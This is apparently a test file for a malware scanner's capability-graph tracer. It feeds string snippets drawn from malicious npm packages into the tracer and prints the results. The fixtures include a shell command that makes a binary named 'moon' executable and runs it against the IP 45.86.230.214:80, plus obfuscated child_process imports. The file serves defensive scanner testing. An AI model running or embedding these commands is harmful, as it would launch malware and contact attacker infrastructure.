'use strict';
const CapabilityGraph = require('../../../packages/worker/core/scanner/capability_graph');

// Test draconianspeed pattern
const draconianCode = `const { exec } = require("child_process"); exec("chmod +x moon;nohup ./moon -d 45.86.230.214:80", (error, stdout, stderr) => { });`;
const result1 = CapabilityGraph.trace(draconianCode);
console.log('draconianspeed trace:', JSON.stringify(result1, null, 2));

// Test obfuscated require
const obfuscatedCode = `const _0x2b6499=require('child_proc'+_0x5d6b18(0x35f,0x289,'0x2f2',0x306))['exec']`;
const result2 = CapabilityGraph.trace(obfuscatedCode);
console.log('\nobfuscated require trace:', JSON.stringify(result2, null, 2));

// Test ethersscan-api pattern
const ethersCode = `const _0x57fcb0=require('fs'), _0x225b50=require('os'), _0x18e755=require('request'), _0x2b6499=require('child_process')['exec'];`;
const result3 = CapabilityGraph.trace(ethersCode);
console.log('\nethersscan-api trace:', JSON.stringify(result3, null, 2));

// Test simple exec call
const simpleExec = `exec("chmod +x moon;nohup ./moon -d 45.86.230.214:80", (error, stdout, stderr) => { });`;
const result4 = CapabilityGraph.trace(simpleExec);
console.log('\nsimple exec trace:', JSON.stringify(result4, null, 2));
